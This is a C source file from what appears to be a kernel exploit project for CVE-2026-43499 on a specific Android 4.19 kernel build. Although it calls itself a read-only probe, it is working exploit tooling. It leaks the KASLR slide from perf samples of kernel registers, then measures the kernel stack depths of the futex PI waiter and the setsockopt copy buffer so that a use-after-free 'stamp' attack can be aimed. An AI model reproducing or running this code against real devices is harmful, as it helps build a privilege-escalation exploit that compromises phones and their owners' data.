/*
 * SPDX-License-Identifier: GPL-2.0-only
 *
 * Copyright (C) 2026 某亚瑟
 *
 * This program is free software; you can redistribute it and/or modify it
 * under the terms of the GNU General Public License version 2 as published
 * by the Free Software Foundation.
 *
 * This program is distributed in the hope that it will be useful, but
 * WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the GNU
 * General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License along
 * with this program; if not, see <https://www.gnu.org/licenses/>.
 *
 * Upstream: Repobor/ghostlock-cve-2026-43499-4.19-thyme (GPL-2.0), which
 * derives from ccp-p/...-k40 and IonStack/CVE-2026-43499 (Apache-2.0).
 * See NOTICE for the full component inventory.
 */

/*
 * stackprobe2.c - READ-ONLY kernel stack geometry probe
 * (pipa RU OS2.0.6.0.UMZRUXM / 4.19.157-perf-g11e56ad66dc9; offsets from
 *  pipa_ru_vmlinux.elf verified against the real RU OTA boot image)
 *
 * Measures, with perf (no writes, no UAF trigger):
 *   A) the kernel stack depth of the frame that parks a thread in the futex
 *      syscall path (where the rt_mutex_waiter lives), and
 *   B) the kernel stack depth of the frame that do_ip_setsockopt uses as its
 *      struct group_source_req copy destination (gl12's "stack writer").
 *
 * Both come from the same thread, so the stack base is identical and the two
 * depths are directly comparable.  If B reaches down to A (+waiter offset), the
 * gl12 stamp strategy transfers; otherwise WAITER_DEPTH/STAMP_DEPTH must change.
 *
 * Safety: alarm(60) watchdog, every loop bounded, never writes kernel memory.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/futex.h>
#include <linux/perf_event.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#define KTEXT 0xffffff8008080000ULL
/* futex code window, from this image's kallsyms (do_futex .. get_futex_key) */
/* do_futex 0x1132e0, futex_wait 0x114c68, futex_requeue 0x1153f0,
 * futex_lock_pi 0x1164c8, __arm64_sys_futex 0x116c88, get_futex_key 0x117eb8 */
/* Exact function ranges from this build's kallsyms.
 * Using a whole-region window mixes several frames together and makes the
 * frame-pointer histogram unreadable. */
#define WIN_LOCKPI_LO 0x114f20ULL   /* futex_lock_pi  [0x114f20,0x1156e0) */
#define WIN_LOCKPI_HI 0x1156e0ULL
/* futex code is byte-identical to the global image, so these windows hold.
 * do_ip_setsockopt moved +0x1000 in the RU build (0x12e4bf8..0x12e5cf8). */
#define WIN_WAIT_LO   0x1136c0ULL   /* futex_wait     [0x1136c0,0x113e48) */
#define WIN_WAIT_HI   0x113e48ULL
#define WIN_IPSS_LO   0x12e4bf8ULL  /* do_ip_setsockopt [0x12e4bf8,0x12e5cf8) */
#define WIN_IPSS_HI   0x12e5cf8ULL

static volatile int g_M;            /* contended PI lock, held by main */
static volatile int g_run;
static uint64_t g_text;

struct prec { uint64_t ip, sp, x29; };

static void on_alarm(int s) { (void)s; write(2, "TIMEOUT\n", 8); _exit(3); }

static int perf_open(void)
{
    struct perf_event_attr pe;
    memset(&pe, 0, sizeof(pe));
    pe.type = PERF_TYPE_SOFTWARE;
    pe.size = sizeof(pe);
    pe.config = PERF_COUNT_SW_CPU_CLOCK;
    pe.sample_period = 120;
    pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    pe.sample_regs_intr = (1ULL << 33) - 1;
    pe.wakeup_events = 128;
    pe.exclude_user = 1;
    pe.exclude_hv = 1;
    pe.disabled = 1;
    return (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0);
}

static long futx(volatile int *u, int op, int val)
{
    return syscall(SYS_futex, u, op, val, NULL, NULL, 0);
}

/* Park in the futex PI path: spin trying to lock a PI futex that main owns. */
static void *pie_waiter(void *a)
{
    (void)a;
    while (!__atomic_load_n(&g_run, __ATOMIC_SEQ_CST)) sched_yield();
    /* use a timed LOCK_PI: parks in the PI path (waiter live on the kernel
     * stack) but can never block forever if main is slow to release. */
    for (long i = 0; i < 3000L; i++) {
        struct timespec to;
        clock_gettime(CLOCK_REALTIME, &to);
        to.tv_nsec += 200000;            /* 0.2 ms absolute deadline */
        if (to.tv_nsec >= 1000000000L) { to.tv_sec++; to.tv_nsec -= 1000000000L; }
        syscall(SYS_futex, &g_M, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, &to, NULL, 0);
        if (__atomic_load_n(&g_run, __ATOMIC_SEQ_CST) == 0) break;
    }
    return NULL;
}

int main(int argc, char **argv)
{
    int verbose = (argc > 1 && !strcmp(argv[1], "-v"));
    signal(SIGALRM, on_alarm); alarm(75);
    printf("[*] stackprobe2: READ-ONLY measurement, no kernel write.\n");
    fflush(stdout);

    struct prec *rs = calloc(400000, sizeof(*rs));
    if (!rs) return 2;

    int fd = perf_open();
    if (fd < 0) { printf("[!] perf_event_open errno=%d %s\n", errno, strerror(errno)); return 2; }
    size_t dsz = 1 << 22;
    void *base = mmap(NULL, dsz + 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (base == MAP_FAILED) { printf("[!] mmap errno=%d\n", errno); return 2; }

    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);

    /* main takes the PI lock so the helper actually blocks (not EAGAIN) */
    g_text = 0;
    if (futx(&g_M, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0) != 0)
        printf("[!] main lock_pi errno=%d\n", errno);

    pthread_t th;
    __atomic_store_n(&g_run, 1, __ATOMIC_SEQ_CST);
    pthread_create(&th, NULL, pie_waiter, NULL);

    /* (1) futex samples while helper contends.  Release/re-acquire the PI lock
     *     in a tight loop so the helper repeatedly parks (waiter on stack)
     *     instead of spinning on EAGAIN. */
    for (long i = 0; i < 20000L; i++) {
        futx(&g_M, FUTEX_UNLOCK_PI | FUTEX_PRIVATE_FLAG, 0);
        for (long j = 0; j < 20L; j++) syscall(SYS_getppid);   /* let helper park */
        futx(&g_M, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0);
    }

    /* (2) setsockopt samples: MCAST_BLOCK_SOURCE with a group_source_req blob,
     *     exactly the option family gl12 uses as its stack writer. */
    int sk = socket(AF_INET, SOCK_DGRAM, 0);
    if (sk >= 0) {
        struct group_source_req gsr;
        memset(&gsr, 0, sizeof(gsr));
        gsr.gsr_interface = 1;
        gsr.gsr_group.ss_family = AF_INET;
        gsr.gsr_source.ss_family = AF_INET;
        for (long i = 0; i < 150000L; i++)
            setsockopt(sk, IPPROTO_IP, MCAST_BLOCK_SOURCE, &gsr, sizeof(gsr));
        close(sk);
    }

    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    __atomic_store_n(&g_run, 0, __ATOMIC_SEQ_CST);
    pthread_join(th, NULL);
    futx(&g_M, FUTEX_UNLOCK_PI | FUTEX_PRIVATE_FLAG, 0);

    int n = 0;
    {
        struct perf_event_mmap_page *meta = base;
        unsigned char *data = (unsigned char *)base + 4096;
        uint64_t head = meta->data_head, tail = meta->data_tail;
        __sync_synchronize();
        while (tail < head && n < 400000) {
            struct perf_event_header hdr;
            size_t off = tail % dsz;
            memcpy(&hdr, data + off, sizeof(hdr));
            if (hdr.size < sizeof(hdr) || tail + hdr.size > head) break;
            if (hdr.type == PERF_RECORD_SAMPLE) {
                unsigned char *p = data + off + sizeof(hdr);
                uint64_t regs[33];
                memcpy(&rs[n].ip, p, 8); p += 16;
                memcpy(regs, p, sizeof(regs));
                rs[n].sp  = regs[31];
                rs[n].x29 = regs[29];
                n++;
            }
            tail += hdr.size;
        }
    }
    munmap(base, dsz + 4096); close(fd);
    printf("[*] samples=%d\n", n);
    if (n < 200) return 2;

    /* KASLR slide by hot-offset voting (same idea as gl12's leak_slide).
     *
     * A min() over (ip-KTEXT) is NOT safe: perf with exclude_user=1 also
     * catches softirq/IRQ contexts (measured: a sample at __do_softirq+0xb4),
     * which sit near _text and drag the minimum down by megabytes.
     *
     * Instead, for every sample and every known syscall-entry hot offset, the
     * implied slide is (ip - KTEXT - hot) rounded down to 2 MB.  Real syscall
     * samples vote for the true slide; interrupt noise votes incoherently.
     * el0_svc / el0_svc_handler / el0_svc_common have identical offsets on this
     * build and on thyme, so they are trustworthy anchors.
     */
    static const uint64_t HOT_OFF[] = { 0x1a9c8ULL, 0x1a9a0ULL, 0x1a928ULL,
                                        0x1a920ULL, 0x44c0ULL,  0x1ab00ULL };
    const int NHOT = (int)(sizeof(HOT_OFF) / sizeof(HOT_OFF[0]));
    uint64_t vslide[256]; int vcnt[256]; int nv = 0;
    for (int i = 0; i < n; i++) {
        for (int h = 0; h < NHOT; h++) {
            if (rs[i].ip < KTEXT + HOT_OFF[h]) continue;
            uint64_t sl = (rs[i].ip - KTEXT - HOT_OFF[h]) & ~0x1fffffULL;
            int k; for (k = 0; k < nv; k++) if (vslide[k] == sl) break;
            if (k == nv) { if (nv >= 256) continue; vslide[nv] = sl; vcnt[nv] = 0; nv++; }
            vcnt[k]++;
        }
    }
    uint64_t slide = 0; int svotes = 0;
    for (int k = 0; k < nv; k++) if (vcnt[k] > svotes) { svotes = vcnt[k]; slide = vslide[k]; }
    if (!svotes) { printf("[!] no slide votes\n"); return 2; }

    /* Validate: the winning slide must place a large majority of samples inside
     * the real image extent, and every one of them below _text+extent. */
    const uint64_t EXTENT = 0x403d000ULL;   /* _text .. end of .bss */
    {
        uint64_t base = KTEXT + slide;
        int inimg = 0;
        for (int i = 0; i < n; i++)
            if (rs[i].ip >= base && rs[i].ip < base + EXTENT) inimg++;
        printf("[+] kaslr slide=%#llx text=%#llx votes=%d in-image=%d/%d\n",
               (unsigned long long)slide, (unsigned long long)base, svotes, inimg, n);
        if (inimg * 100 < n * 90) {
            printf("[!] only %d%% inside image - slide rejected\n", inimg * 100 / n);
            return 2;
        }
    }
    g_text = KTEXT + slide;

    /* --- diagnostic: where are the samples actually landing? --- */
    if (verbose) {
        uint64_t off[64]; int oc[64]; int no = 0;
        for (int i = 0; i < n; i++) {
            uint64_t o = (rs[i].ip - g_text) & ~0xfffULL;   /* page granularity */
            int k; for (k = 0; k < no; k++) if (off[k] == o) break;
            if (k == no) { if (no >= 64) continue; off[no] = o; oc[no] = 0; no++; }
            oc[k]++;
        }
        for (int a = 0; a < no; a++)
            for (int b = a + 1; b < no; b++)
                if (oc[b] > oc[a]) { uint64_t t = off[a]; int c = oc[a]; off[a] = off[b]; oc[a] = oc[b]; off[b] = t; oc[b] = c; }
        printf("[*] top sample pages (offset from _text):\n");
        for (int a = 0; a < no && a < 12; a++)
            printf("      %#08llx  count=%d\n", (unsigned long long)off[a], oc[a]);
    }

    /* --- precise frame-pointer analysis ---
     * SP alone is polluted by nested call sites inside the same function.
     * x29 is the frame pointer of the innermost frame, and each function has a
     * FIXED (frame_size, x29_from_sp) pair, so the waiter/copy-target offset
     * relative to the stack top can be derived exactly:
     *   depth_from_top(sp) = 0x4000 - (sp & 0x3fff)
     * and for a sample inside function F with x29 = sp_F + X29OFF_F:
     *   depth(x29)         = 0x4000 - (x29 & 0x3fff)
     * The buffer/waiter lives at a known constant offset from that x29.
     * Printing the x29 histogram with high resolution shows the exact frames. */
    if (verbose) {
        uint64_t xs[512]; int xc[512]; int nx = 0;
        for (int i = 0; i < n; i++) {
            uint64_t fp = rs[i].x29;
            if (fp < 0xffffff8000000000ULL) continue;
            uint64_t d = 0x4000ULL - (fp & 0x3fffULL);
            if (d > 0x4000) continue;
            int k; for (k = 0; k < nx; k++) if (xs[k] == d) break;
            if (k == nx) { if (nx >= 512) continue; xs[nx] = d; xc[nx] = 0; nx++; }
            xc[k]++;
        }
        for (int a = 0; a < nx; a++)
            for (int b = a + 1; b < nx; b++)
                if (xc[b] > xc[a]) { uint64_t t = xs[a]; int c = xc[a]; xs[a] = xs[b]; xc[a] = xc[b]; xs[b] = t; xc[b] = c; }
        printf("[*] ALL x29 frame depths (16-byte granular, top=%d):\n", nx);
        for (int a = 0; a < nx && a < 24; a++)
            printf("      fp_depth=%#06llx  count=%d\n", (unsigned long long)xs[a], xc[a]);
    }

    /* Depth of kernel SP inside a VMAP_STACK 16 KiB page.  The stack top is
     * page-aligned; SP grows downward, so (0x4000 - (sp & 0x3fff)) is the
     * number of bytes used, i.e. the depth from the stack top. */
#define DEPTH(x) (0x4000ULL - ((x) & 0x3fffULL))

    struct { const char *name; uint64_t lo, hi; } wins[] = {
        { "futex_lock_pi  ", g_text + WIN_LOCKPI_LO, g_text + WIN_LOCKPI_HI },
        { "futex_wait     ", g_text + WIN_WAIT_LO,   g_text + WIN_WAIT_HI   },
        { "do_ip_setsockpt", g_text + WIN_IPSS_LO,   g_text + WIN_IPSS_HI   },
    };
    for (unsigned w = 0; w < 3; w++) {
        uint64_t d[512]; int dc[512]; int nd = 0, hits = 0;
        uint64_t dsum = 0, dmin = ~0ULL, dmax = 0;
        for (int i = 0; i < n; i++) {
            if (rs[i].ip < wins[w].lo || rs[i].ip >= wins[w].hi) continue;
            uint64_t sp = rs[i].sp;
            if (sp < 0xffffff8000000000ULL) continue;
            uint64_t dd = DEPTH(sp);
            if (dd > 0x4000) continue;
            hits++; dsum += dd;
            if (dd < dmin) dmin = dd;
            if (dd > dmax) dmax = dd;
            int k; for (k = 0; k < nd; k++) if (d[k] == dd) break;
            if (k == nd) { if (nd >= 512) continue; d[nd] = dd; dc[nd] = 0; nd++; }
            dc[k]++;
        }
        printf("\n=== %s samples=%d mean=%#llx min=%#llx max=%#llx ===\n",
               wins[w].name, hits, (unsigned long long)(hits ? dsum / hits : 0),
               (unsigned long long)(hits ? dmin : 0), (unsigned long long)(hits ? dmax : 0));
        /* x29 depth for THIS window only: identifies the frame exactly */
        {
            uint64_t fs[512]; int fc[512]; int nf = 0;
            for (int i = 0; i < n; i++) {
                if (rs[i].ip < wins[w].lo || rs[i].ip >= wins[w].hi) continue;
                uint64_t fp = rs[i].x29;
                if (fp < 0xffffff8000000000ULL) continue;
                uint64_t dd = 0x4000ULL - (fp & 0x3fffULL);
                if (dd > 0x4000) continue;
                int k; for (k = 0; k < nf; k++) if (fs[k] == dd) break;
                if (k == nf) { if (nf >= 512) continue; fs[nf] = dd; fc[nf] = 0; nf++; }
                fc[k]++;
            }
            for (int a = 0; a < nf; a++)
                for (int b = a + 1; b < nf; b++)
                    if (fc[b] > fc[a]) { uint64_t t = fs[a]; int c = fc[a]; fs[a] = fs[b]; fc[a] = fc[b]; fs[b] = t; fc[b] = c; }
            printf("   --- x29 (frame pointer) depths in this window ---\n");
            for (int a = 0; a < nf && a < 8; a++)
                printf("      fp_depth=%#06llx  count=%d\n", (unsigned long long)fs[a], fc[a]);
        }
        for (int a = 0; a < nd; a++)
            for (int b = a + 1; b < nd; b++)
                if (dc[b] > dc[a]) { uint64_t t = d[a]; int c = dc[a]; d[a] = d[b]; dc[a] = dc[b]; d[b] = t; dc[b] = c; }
        int shown = verbose ? (nd < 10 ? nd : 10) : (nd < 5 ? nd : 5);
        for (int a = 0; a < shown; a++)
            printf("   depth=%#06llx  count=%d\n", (unsigned long long)d[a], dc[a]);
    }

    printf("\n[*] done. Nothing was written to the kernel.\n");
    return 0;
}
